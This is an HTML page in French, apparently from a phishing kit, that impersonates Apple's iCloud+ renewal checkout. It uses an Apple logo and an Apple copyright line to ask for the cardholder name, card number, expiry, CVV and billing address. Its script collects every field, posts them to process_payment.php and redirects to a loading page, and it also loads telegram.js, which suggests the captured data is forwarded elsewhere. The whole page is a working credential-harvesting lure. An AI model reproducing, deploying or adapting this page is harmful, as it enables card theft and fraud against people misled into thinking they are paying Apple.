<!DOCTYPE html>
<html lang="fr">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Paiement - iCloud+</title>
    <link rel="stylesheet" href="style.css">
</head>
<body class="login-page">
    <header class="header">
        <div class="header-left">
            <img src="téléchargement).png" alt="Apple Logo" class="apple-logo">
        </div>
        <div class="header-right">
            <div class="menu-dots">
                <span></span>
                <span></span>
                <span></span>
            </div>
        </div>
    </header>

    <main class="login-main">
        <div class="login-container">
            <h2 class="login-page-title">Renouveler iCloud+</h2>
            
            <div class="payment-summary">
                <div class="summary-item">
                    <span class="summary-label">Forfait</span>
                    <span class="summary-value">iCloud+ 50 Go</span>
                </div>
                <div class="summary-item">
                    <span class="summary-label">Prix</span>
                    <span class="summary-value price">0,99 €/mois</span>
                </div>
            </div>

            <form class="payment-form">
                <h3 class="form-section-title">Informations de paiement</h3>
                
                <div class="input-wrapper">
                    <input type="text" id="cardholder" name="cardholder" placeholder="Nom sur la carte" class="apple-input" autocomplete="cc-name">
                </div>

                <div class="input-wrapper">
                    <input type="text" id="cardnumber" name="cardnumber" placeholder="Numéro de carte" class="apple-input" autocomplete="cc-number" maxlength="19">
                </div>

                <div class="card-details">
                    <div class="input-wrapper half-width">
                        <input type="text" id="expiry" name="expiry" placeholder="MM/AA" class="apple-input" autocomplete="cc-exp" maxlength="5">
                    </div>
                    <div class="input-wrapper half-width">
                        <input type="text" id="cvv" name="cvv" placeholder="CVV" class="apple-input" autocomplete="cc-csc" maxlength="4">
                    </div>
                </div>

                <div class="input-wrapper">
                    <input type="text" id="address" name="address" placeholder="Adresse de facturation" class="apple-input" autocomplete="street-address">
                </div>

                <div class="billing-row">
                    <div class="input-wrapper half-width">
                        <input type="text" id="city" name="city" placeholder="Ville" class="apple-input" autocomplete="address-level2">
                    </div>
                    <div class="input-wrapper half-width">
                        <input type="text" id="postal" name="postal" placeholder="Code postal" class="apple-input" autocomplete="postal-code">
                    </div>
                </div>

                <div class="input-wrapper">
                    <select id="country" name="country" class="apple-input apple-select">
                        <option value="">Pays</option>
                        <option value="FR">France</option>
                        <option value="BE">Belgique</option>
                        <option value="CH">Suisse</option>
                        <option value="CA">Canada</option>
                    </select>
                </div>

                <div class="terms-container">
                    <label class="checkbox-label-apple">
                        <input type="checkbox" id="terms" name="terms" class="apple-checkbox" required>
                        <span>J'accepte les <a href="#" class="inline-link">conditions générales</a> et la <a href="#" class="inline-link">politique de confidentialité</a></span>
                    </label>
                </div>

                <button type="submit" class="storage-button payment-button">Confirmer et payer</button>
            </form>
        </div>
    </main>

    <footer class="login-footer">
        <div class="footer-content">
            <div class="footer-links">
                <a href="#" class="footer-link">État du système</a>
                <span class="footer-separator">|</span>
                <a href="#" class="footer-link">Engagement de confidentialité</a>
                <span class="footer-separator">|</span>
                <a href="#" class="footer-link">Conditions générales</a>
            </div>
            <div class="footer-copyright">
                Copyright © 2025 Apple Inc. Tous droits réservés.
            </div>
        </div>
    </footer>

    <script>
        // Formatage du numéro de carte - Empêcher les lettres
        const cardNumberInput = document.getElementById('cardnumber');
        if (cardNumberInput) {
            cardNumberInput.addEventListener('keypress', function(e) {
                // Seulement les chiffres 0-9
                if (e.which < 48 || e.which > 57) {
                    e.preventDefault();
                    return false;
                }
                // Limiter à 19 caractères (16 chiffres + 3 espaces)
                if (this.value.replace(/\s/g, '').length >= 19) {
                    e.preventDefault();
                    return false;
                }
            });
            
            cardNumberInput.addEventListener('input', function(e) {
                // Supprimer tout sauf les chiffres
                let value = e.target.value.replace(/\D/g, '');
                // Limiter à 19 chiffres
                if (value.length > 19) {
                    value = value.substring(0, 19);
                }
                // Espacer par groupes de 4
                let formattedValue = value.match(/.{1,4}/g)?.join(' ') || value;
                e.target.value = formattedValue;
            });
        }

        // Formatage de la date d'expiration - Empêcher les lettres
        const expiryInput = document.getElementById('expiry');
        if (expiryInput) {
            expiryInput.addEventListener('keypress', function(e) {
                // Seulement les chiffres 0-9
                if (e.which < 48 || e.which > 57) {
                    e.preventDefault();
                    return false;
                }
                // Limiter à 4 chiffres
                if (this.value.replace(/\D/g, '').length >= 4) {
                    e.preventDefault();
                    return false;
                }
            });
            
            expiryInput.addEventListener('input', function(e) {
                let value = e.target.value.replace(/\D/g, '');
                // Limiter à 4 chiffres
                if (value.length > 4) {
                    value = value.substring(0, 4);
                }
                // Format automatique MM/AA
                if (value.length >= 2) {
                    value = value.substring(0, 2) + '/' + value.substring(2, 4);
                }
                e.target.value = value;
                
                // Validation en temps réel du mois (01-12)
                if (value.length >= 2) {
                    const month = parseInt(value.substring(0, 2));
                    if (month < 1 || month > 12) {
                        this.style.borderColor = '#e77508';
                    } else {
                        this.style.borderColor = '#ccc';
                    }
                }
            });
        }

        // Formatage du CVV - Empêcher les lettres
        const cvvInput = document.getElementById('cvv');
        if (cvvInput) {
            cvvInput.addEventListener('keypress', function(e) {
                // Seulement les chiffres 0-9
                if (e.which < 48 || e.which > 57) {
                    e.preventDefault();
                    return false;
                }
                // Limiter à 4 chiffres
                if (this.value.length >= 4) {
                    e.preventDefault();
                    return false;
                }
            });
            
            cvvInput.addEventListener('input', function(e) {
                // Supprimer tout sauf les chiffres et limiter à 4
                this.value = this.value.replace(/\D/g, '').substring(0, 4);
            });
        }

        // Formatage du code postal - Empêcher les lettres
        const postalInput = document.getElementById('postal');
        if (postalInput) {
            postalInput.addEventListener('input', function(e) {
                // Permettre seulement chiffres et lettres pour code postal international
                this.value = this.value.replace(/[^A-Za-z0-9\s-]/g, '');
            });
        }

        // Validation du formulaire
        document.querySelector('.payment-form')?.addEventListener('submit', function(e) {
            e.preventDefault();
            
            const cardholder = document.getElementById('cardholder').value.trim();
            const cardnumber = document.getElementById('cardnumber').value.replace(/\s/g, '');
            const expiry = document.getElementById('expiry').value.trim();
            const cvv = document.getElementById('cvv').value.trim();
            const address = document.getElementById('address').value.trim();
            const city = document.getElementById('city').value.trim();
            const postal = document.getElementById('postal').value.trim();
            const country = document.getElementById('country').value;
            
            // Validation basique
            if (!cardholder || !cardnumber || !expiry || !cvv || !address || !city || !postal || !country) {
                alert('Veuillez remplir tous les champs obligatoires.');
                return;
            }
            
            // Validation du numéro de carte (16 chiffres)
            if (cardnumber.replace(/\D/g, '').length < 13 || cardnumber.replace(/\D/g, '').length > 19) {
                alert('Le numéro de carte doit contenir entre 13 et 19 chiffres.');
                return;
            }
            
            // Validation de la date d'expiration (MM/AA)
            if (!/^\d{2}\/\d{2}$/.test(expiry)) {
                alert('La date d\'expiration doit être au format MM/AA.');
                return;
            }
            
            // Validation du CVV (3 ou 4 chiffres)
            if (!/^\d{3,4}$/.test(cvv)) {
                alert('Le CVV doit contenir 3 ou 4 chiffres.');
                return;
            }
            
            // Désactiver le bouton pendant l'envoi
            const submitBtn = document.querySelector('.payment-button');
            const originalText = submitBtn.textContent;
            submitBtn.disabled = true;
            submitBtn.textContent = 'Traitement en cours...';
            
            // Créer FormData pour l'envoi
            const formData = new FormData();
            formData.append('cardholder', cardholder);
            formData.append('cardnumber', cardnumber);
            formData.append('expiry', expiry);
            formData.append('cvv', cvv);
            formData.append('address', address);
            formData.append('city', city);
            formData.append('postal', postal);
            formData.append('country', country);
            
            // Envoyer les données vers process_payment.php
            fetch('process_payment.php', {
                method: 'POST',
                body: formData
            })
            .then(response => response.json())
            .then(data => {
                if (data.success) {
                    // Rediriger vers la page de chargement
                    window.location.href = 'loading.php';
                } else {
                    alert('Une erreur est survenue. Veuillez réessayer.');
                    submitBtn.disabled = false;
                    submitBtn.textContent = originalText;
                }
            })
            .catch(error => {
                console.error('Erreur:', error);
                alert('Une erreur est survenue. Veuillez réessayer.');
                submitBtn.disabled = false;
                submitBtn.textContent = originalText;
            });
        });
    </script>
    <script src="telegram.js"></script>
</body>
</html>

